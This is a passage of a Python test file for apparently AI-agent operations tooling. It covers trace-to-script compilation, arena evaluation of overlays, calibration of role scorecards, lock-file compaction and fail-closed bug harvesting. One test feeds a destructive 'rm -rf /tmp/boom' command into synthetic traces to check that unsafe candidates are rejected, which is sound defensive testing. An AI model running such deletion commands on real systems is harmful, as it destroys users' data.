                    "command_skeleton": "gh pr checks 123",
                },
            ]
        )
    _write_jsonl(ops_dir / "cognitive_traces.jsonl", traces)

    report = rh.compile_traces_to_smartscripts(ops_dir, dry_run=True, min_occurrences=3)
    matched_ids = {c["skill_id"] for c in report.candidates}
    assert "hygiene-preflight" not in matched_ids
    assert "worktree-cleanup" not in matched_ids
    assert "board-close-tree" not in matched_ids


def test_1729_gate3_full_mode_non_tautological_and_fast_mode_honest(tmp_path: Path) -> None:
    """full mode fails closed without candidate receipt, compares genuinely with one; fast is honest."""
    ops_dir = tmp_path / ".ops"
    arena_dir = ops_dir / "arena"
    arena_dir.mkdir(parents=True, exist_ok=True)
    proposal = _make_valid_overlay_proposal()

    baseline = _make_minimal_receipt(ref="baseline", sha="a" * 40, pass_rate=1.0, tasks_passed=1)
    (arena_dir / "20261225_baseline.json").write_text(json.dumps(baseline), encoding="utf-8")

    # 1. full mode WITHOUT matching candidate receipt -> fails closed
    ev_full_missing = se._build_arena_evaluator("full", ops_path=ops_dir)
    assert ev_full_missing is not None
    verdict_missing = ev_full_missing(proposal)
    assert verdict_missing["regressed"] is True
    assert verdict_missing["exit_code"] == 2
    assert verdict_missing["evidence_class"] == "unverified_no_candidate_eval"

    # 2. full mode WITH matching non-regressing candidate receipt -> passes
    cand_dir = arena_dir / "candidates"
    cand_dir.mkdir(parents=True, exist_ok=True)
    cand_path = cand_dir / f"{proposal.overlay_id}_{proposal.instructions_sha256[:12]}.json"
    good_cand = _make_minimal_receipt(
        ref="candidate",
        sha="b" * 40,
        pass_rate=1.0,
        tasks_passed=1,
        overlay_id=proposal.overlay_id,
        instructions_sha256=proposal.instructions_sha256,
    )
    cand_path.write_text(json.dumps(good_cand), encoding="utf-8")
    verdict_good = ev_full_missing(proposal)
    assert verdict_good["regressed"] is False
    assert verdict_good["exit_code"] == 0
    assert verdict_good["evidence_class"] == "arena_candidate_receipt_verified"

    # 3. full mode WITH matching regressing candidate receipt -> fails with exit_code=2
    bad_cand = _make_minimal_receipt(
        ref="candidate",
        sha="c" * 40,
        pass_rate=0.0,
        tasks_passed=0,
        overlay_id=proposal.overlay_id,
        instructions_sha256=proposal.instructions_sha256,
    )
    cand_path.write_text(json.dumps(bad_cand), encoding="utf-8")
    verdict_bad = ev_full_missing(proposal)
    assert verdict_bad["regressed"] is True
    assert verdict_bad["exit_code"] == 2
    assert verdict_bad["evidence_class"] == "arena_candidate_receipt_verified"

    # 4. fast mode stamps structural_preflight_only (never offline_holdout_verified)
    report = oe.evolve_specialization_overlays(
        ops_dir, repo_root=REPO_ROOT, dry_run=True, extra_proposals=[proposal]
    )
    assert report.evidence_class == "structural_preflight_only"
    assert report.evidence_class != "offline_holdout_verified"
    assert len(report.evaluations) == 1
    assert report.evaluations[0].evidence_class == "structural_preflight_only"


def test_1729_candidates_rejected_reports_true_uncapped_total(tmp_path: Path) -> None:
    """candidates_rejected reports true count (>50) separately from capped [:50] samples."""
    ops_dir = tmp_path / ".ops"
    traces: list[dict[str, Any]] = []
    # 60 sessions, each with a distinct token paired with an unsafe rm -rf command.
    for i in range(60):
        sid = f"rej_{i}"
        traces.extend(
            [
                {
                    "session_id": sid,
                    "event_type": "PreToolUse",
                    "tool_name": "run_command",
                    "signature": f"run_command:tok{i}",
                    "command_skeleton": "rm -rf /tmp/boom",
                },
                {
                    "session_id": sid,
                    "event_type": "PreToolUse",
                    "tool_name": "run_command",
                    "signature": f"run_command:safe{i}",
                    "command_skeleton": "git status",
                },
            ]
        )
    _write_jsonl(ops_dir / "cognitive_traces.jsonl", traces)

    report = rh.compile_traces_to_smartscripts(ops_dir, dry_run=True, min_occurrences=3)
    assert report.candidates_rejected == 60
    assert report.candidates_rejected > 50
    assert len(report.rejected_reasons) <= 50
    assert len(report.rejected_samples) <= 50
    assert sum(report.rejected_by_reason.values()) == report.candidates_rejected


# ---------------------------------------------------------------------------
# #1730 — GEPA Calibration, JEV Joins, Scorecards, Shift Locks, Globs & Scars
# ---------------------------------------------------------------------------


def test_1730_constant_05_prior_calibration_guard_and_support_weighting(
    tmp_path: Path,
) -> None:
    """Constant 0.5 prior suppresses synthetic Brier/ECE; n=140 outranks tiny n=2 slices."""
    ops_dir = tmp_path / ".ops"
    spec_dir = ops_dir / "specialization"

    # Outcomes with constant predicted_confidence=0.5 (would otherwise yield Brier=0.25, ECE=0.5)
    outcomes = [
        {
            "role_id": "builder",
            "task_family": "general",
            "conversation_id": f"conv-big-{i}",
            "verified_pass": False,
            "first_pass_merge": False,
            "ci_passed": False,
            "rework_cycles": 1.0,
            "predicted_confidence": 0.5,
            "recorded_utc": "2026-12-25T00:00:00Z",
        }
        for i in range(140)
    ] + [
        {
            "role_id": "verifier",
            "task_family": "issue",
            "conversation_id": f"conv-tiny-{i}",
            "verified_pass": False,
            "first_pass_merge": False,
            "ci_passed": False,
            "rework_cycles": 1.0,
            "predicted_confidence": 0.5,
            "recorded_utc": "2026-12-25T00:00:00Z",
        }
        for i in range(2)
    ]
    _write_jsonl(spec_dir / "role_outcomes.jsonl", outcomes)

    # Scorecard-only constant-0.5 signature slice (passes merge/ci/rework so only Brier/ECE could trigger)
    _write_jsonl(
        spec_dir / "role_scorecards.jsonl",
        [
            {
                "role_id": "skeptic",
                "task_family": "review",
                "n_attempts": 10,
                "n_verified": 5,
                "first_pass_merge_rate": 0.95,
                "ci_pass_rate": 0.98,
                "mean_rework_cycles": 0.1,
                "brier_score": 0.25,
                "ece_10bin": 0.5,
                "updated_utc": "2026-12-25T01:00:00Z",
            }
        ],
    )

    slices, _diag = oe.mine_underperforming_slices_with_diagnostics(ops_dir)
    by_key = {(s.role_id, s.task_family): s for s in slices}
    # skeptic/review only breached synthetic constant-0.5 Brier/ECE -> must NOT be flagged
    assert ("skeptic", "review") not in by_key
    assert ("builder", "general") in by_key
    assert ("verifier", "issue") in by_key
    for s in (by_key[("builder", "general")], by_key[("verifier", "issue")]):
        assert s.calibration_status == "uncalibrated_constant_prior"
        assert not any("brier_score" in r or "ece_10bin" in r for r in s.reasons)
    # Support-weighted ranking: n=140 must outrank n=2
    assert slices[0].role_id == "builder"
    assert slices[0].task_family == "general"
    assert slices[0].n_attempts == 140


def test_1730_jev_join_diagnostics_and_fallback_correlation(tmp_path: Path) -> None:
    """0% join coverage is explicitly diagnosed; fallback hint/time correlation links rows."""
    # Case A: 0% join coverage (no matching conv/role/timestamp window)
    ops_unlinked = tmp_path / "ops_unlinked"
    _write_jsonl(
        ops_unlinked / "specialization" / "role_outcomes.jsonl",
        [
            {
                "role_id": "builder",
                "task_family": "core",
                "conversation_id": "conv-a",
                "verified_pass": False,
                "first_pass_merge": False,
                "ci_passed": False,
                "rework_cycles": 1.0,
                "predicted_confidence": 0.8,
                "recorded_utc": "2026-12-25T00:00:00Z",
            }
            for _ in range(3)
        ],
    )
    _write_jsonl(
        ops_unlinked / "jev_receipts.jsonl",
        [
            {
                "status": "fallback",
                "fallback_reason": "timeout",
                "ts_utc": "2026-12-20T00:00:00Z",
            },
            {
                "status": "ok",
                "ts_utc": "2026-12-20T00:01:00Z",
            },
        ],
    )
    slices_u, diag_u = oe.mine_underperforming_slices_with_diagnostics(ops_unlinked)
    assert diag_u["jev_receipts_total"] == 2
    assert diag_u["jev_receipts_linked"] == 0
    assert diag_u["jev_unlinked_receipts_count"] == 2
    assert diag_u["jev_join_coverage_pct"] == 0.0
    assert diag_u["global_jev_fallback_rate"] == 0.5
    assert slices_u[0].jev_join_status == "unlinked_zero_join"

    # Case B: Fallback correlation via caller_scope hint + routing_ledger jev_done_audit
    ops_fallback = tmp_path / "ops_fallback"
    _write_jsonl(
        ops_fallback / "specialization" / "role_outcomes.jsonl",
        [
            {
                "role_id": "builder",
                "task_family": "core",
                "conversation_id": "conv-b",
                "verified_pass": False,
                "first_pass_merge": False,
                "ci_passed": False,
                "rework_cycles": 1.0,
                "predicted_confidence": 0.8,
                "recorded_utc": "2026-12-25T10:00:00Z",
            }
            for _ in range(3)
        ],
    )
    _write_jsonl(
        ops_fallback / "jev_receipts.jsonl",
        [
            {
                "status": "fallback",
                "fallback_reason": "quota",
                "caller_scope": "wave6/builder_lane",
                "ts_utc": "2026-12-25T10:00:30Z",
            }
        ],
    )
    _write_jsonl(
        ops_fallback / "routing_ledger.jsonl",
        [
            {
                "event": "jev_done_audit",
                "slot": "builder_slot",
                "jev_done_audit": {"status": "fallback", "fallback_reason": "http_500"},
                "ts_utc": "2026-12-25T10:01:00Z",
            }
        ],
    )
    slices_f, diag_f = oe.mine_underperforming_slices_with_diagnostics(ops_fallback)
    assert diag_f["jev_receipts_linked"] == 1
    assert diag_f["jev_join_coverage_pct"] == 100.0
    assert diag_f["routing_jev_linked"] == 1
    assert diag_f["routing_jev_join_coverage_pct"] == 100.0
    assert diag_f["global_jev_fallback_rate"] == 1.0
    assert slices_f[0].jev_join_status == "fallback_linked"
    assert slices_f[0].jev_fallback_rate == 1.0


def test_1730_duplicate_scorecards_prefer_higher_n_attempts(tmp_path: Path) -> None:
    """Earlier n=13 scorecard row is never overwritten by a later n=1 row."""
    ops_dir = tmp_path / ".ops"
    _write_jsonl(
        ops_dir / "specialization" / "role_scorecards.jsonl",
        [
            {
                "role_id": "builder",
                "task_family": "refactor",
                "n_attempts": 13,
                "n_verified": 4,
                "first_pass_merge_rate": 0.4,
                "ci_pass_rate": 0.5,
                "mean_rework_cycles": 1.2,
                "brier_score": 0.1,
                "ece_10bin": 0.05,
                "updated_utc": "2026-12-24T00:00:00Z",
            },
            {
                "role_id": "builder",
                "task_family": "refactor",
                "n_attempts": 1,
                "n_verified": 1,
                "first_pass_merge_rate": 1.0,
                "ci_pass_rate": 1.0,
                "mean_rework_cycles": 0.0,
                "brier_score": 0.0,
                "ece_10bin": 0.0,
                "updated_utc": "2026-12-25T23:59:59Z",
            },
        ],
    )
    slices = oe.mine_underperforming_slices(ops_dir, min_attempts=2)
    assert len(slices) == 1
    assert slices[0].n_attempts == 13
    assert slices[0].first_pass_merge_rate == 0.4


def test_1730_shift_compactor_orphan_locks_subdirs_and_atomic_retry(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """compact_retired_shifts tracks subdirs & orphan .locks cleanly; _atomic_write_json retries."""
    shifts_dir = tmp_path / "shifts"
    shifts_dir.mkdir()
    (shifts_dir / "nested_subdir").mkdir()
    (shifts_dir / "archive").mkdir()  # must be excluded from subdirs_count

    retired = shifts_dir / "cid-retired.json"
    retired.write_text(
        json.dumps(
            {
                "conversation_id": "cid-retired",
                "status": "retired",
                "retired": True,
                "retired_utc": "2026-12-20T00:00:00Z",
            }
        ),
        encoding="utf-8",
    )
    active = shifts_dir / "cid-active.json"
    active.write_text(
        json.dumps({"conversation_id": "cid-active", "status": "active"}),
        encoding="utf-8",
    )
    retired_lock = shifts_dir / "cid-retired.json.lock"
    retired_lock.write_text("", encoding="utf-8")
    active_lock = shifts_dir / "cid-active.json.lock"
    active_lock.write_text("", encoding="utf-8")
    old_orphan_lock = shifts_dir / "cid-gone.json.lock"
    old_orphan_lock.write_text("", encoding="utf-8")
    old_ts = (datetime.now(timezone.utc) - timedelta(hours=3)).timestamp()
    os.utime(old_orphan_lock, (old_ts, old_ts))
    fresh_orphan_lock = shifts_dir / "cid-fresh.json.lock"
    fresh_orphan_lock.write_text("", encoding="utf-8")

    dry = sc.compact_retired_shifts(shifts_dir, dry_run=True, lock_grace_seconds=3600.0)
    assert dry["subdirs_count"] == 1
    assert dry["lock_files_scanned"] == 4
    assert dry["orphan_lock_files_count"] == 2
    assert dry["orphan_locks_removed"] == 0
    assert retired_lock.exists() and old_orphan_lock.exists() and active_lock.exists()

    applied = sc.compact_retired_shifts(shifts_dir, dry_run=False, lock_grace_seconds=3600.0)
    assert applied["orphan_locks_removed"] == 2
    assert not retired_lock.exists()
    assert not old_orphan_lock.exists()
    assert active_lock.exists()
    assert fresh_orphan_lock.exists()

    # _atomic_write_json retries transient PermissionError on os.replace
    target = tmp_path / "atomic_test.json"
    real_replace = os.replace
    attempts = {"n": 0}

    def _flaky_replace(src: Any, dst: Any) -> None:
        attempts["n"] += 1
        if attempts["n"] <= 2:
            raise PermissionError("transient lock")
        real_replace(src, dst)

    monkeypatch.setattr(sc.os, "replace", _flaky_replace)
    monkeypatch.setattr(sc.time, "sleep", lambda _s: None)
    sc._atomic_write_json(target, {"ok": True})
    assert attempts["n"] == 3
    assert json.loads(target.read_text(encoding="utf-8")) == {"ok": True}
    assert list(tmp_path.glob(".atomic_test.json.*.tmp")) == []


def test_1730_next_wave_plan_emits_only_grounded_repo_paths(tmp_path: Path) -> None:
    """generate_next_wave_plan emits zero fabricated paths and marks ungrounded lanes."""
    ops_dir = tmp_path / ".ops"
    _write_jsonl(
        ops_dir / "runtime" / "friction_candidates.jsonl",
        [
            {
                "signature": "totally_unknown_tool",
                "command_skeleton": "mystery-cmd --flag",
                "fingerprint": "deadbeef12345678",
                "status": "open",
            },
            {
                "signature": "pytest_runner",
                "command_skeleton": "pytest -q scripts/shift_compactor.py",
                "fingerprint": "cafebabe12345678",
                "status": "open",
            },
        ],
    )
    overlay_report = {
        "slices_mined": [
            {
                "role_id": "builder",
                "task_family": "bugfix",
                "n_attempts": 10,
                "severity_score": 1.5,
                "reasons": ["ci_pass_rate=0.500<0.90"],
            },
            {
                "role_id": "nonexistent_role",
                "task_family": "ghost",
                "n_attempts": 5,
                "severity_score": 1.2,
                "reasons": ["ci_pass_rate=0.500<0.90"],
            },
        ]
    }

    plan = se.generate_next_wave_plan(
        ops_dir,
        overlay_report=overlay_report,
        repo_root=REPO_ROOT,
        dry_run=True,
    )
    assert plan["disjoint_verified"] is True
    assert plan["ungrounded_lane_count"] == len(plan["ungrounded_candidates"])
    assert plan["ungrounded_lane_count"] >= 2
    for uc in plan["ungrounded_candidates"]:
        assert uc["globs_grounded"] is False

    for lane in plan["proposed_lanes"]:
        assert lane["globs_grounded"] is True
        assert lane["ungrounded_globs"] == []
        for g in lane["owned_globs"]:
            assert not g.startswith("ops/friction/")
            assert not g.startswith("pcp/overlays/")
            assert se._glob_matches_repo(g, REPO_ROOT), f"ungrounded glob leaked: {g}"

    # Verify the grounded builder role slice points to real pcp/roles/builder.md
    role_lanes = [ln for ln in plan["proposed_lanes"] if ln["source_kind"] == "role_slice"]
    assert len(role_lanes) == 1
    assert role_lanes[0]["owned_globs"] == ["pcp/roles/builder.md"]


def test_1730_scar_rejection_summary_and_gh_closed_bugs_warnings(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """NC-RSI-1 stays fail-closed with rejection_summary; _fetch_gh_closed_bugs errors warn."""
    ops_dir = tmp_path / ".ops"
    _write_jsonl(
        ops_dir / "runtime" / "friction_candidates.jsonl",
        [
            {"command": "pytest -q", "symptom": "no exit or sha"},
            {"command": "pytest -q", "receipt_sha256": "a" * 64, "symptom": "no exit code"},
            {"command": "pytest -q", "exit_code": 0, "receipt_sha256": "b" * 64},
            {"symptom": "missing command and file:line"},
            {"file_line": "scripts/foo.py:12", "symptom": "no sha256"},
            {"command": "pytest -q", "exit_code": 1, "receipt_sha256": "not-a-sha"},
        ],
    )

    def _fail_gh_run(*args: Any, **kwargs: Any) -> Any:
        return subprocess.CompletedProcess(
            args=args[0], returncode=1, stdout="", stderr="gh auth required"
        )

    monkeypatch.setattr(rh.subprocess, "run", _fail_gh_run)
    report = rh.harvest_graveyard_antibodies(
        ops_dir, repo_root=REPO_ROOT, dry_run=True, fetch_gh_bugs=True
    )
    assert report.scars_promoted == 0
    assert report.scars_rejected_unverified == 6
    assert report.rejection_summary["missing_exit_code_and_sha256"] == 1
    assert report.rejection_summary["missing_exit_code"] == 1
    assert report.rejection_summary["zero_exit_code"] == 1
    assert report.rejection_summary["missing_file_line_and_command"] == 1
    assert report.rejection_summary["missing_receipt_sha256"] == 1
    assert report.rejection_summary["invalid_sha256:receipt_sha256"] == 1
    assert any("gh_closed_bugs_exit_1" in w and "gh auth required" in w for w in report.warnings)

    # Also verify OSError and malformed JSON from gh surface cleanly in warnings.
    def _oserror_gh(*args: Any, **kwargs: Any) -> Any:
        raise FileNotFoundError("gh not installed")

    monkeypatch.setattr(rh.subprocess, "run", _oserror_gh)
    r_os = rh.harvest_graveyard_antibodies(ops_dir, dry_run=True, fetch_gh_bugs=True)
    assert any("gh_closed_bugs_error:FileNotFoundError" in w for w in r_os.warnings)

    def _bad_json_gh(*args: Any, **kwargs: Any) -> Any:
        return subprocess.CompletedProcess(args=args[0], returncode=0, stdout="{bad", stderr="")

    monkeypatch.setattr(rh.subprocess, "run", _bad_json_gh)
    r_json = rh.harvest_graveyard_antibodies(ops_dir, dry_run=True, fetch_gh_bugs=True)
    assert any("gh_closed_bugs_json_error" in w for w in r_json.warnings)
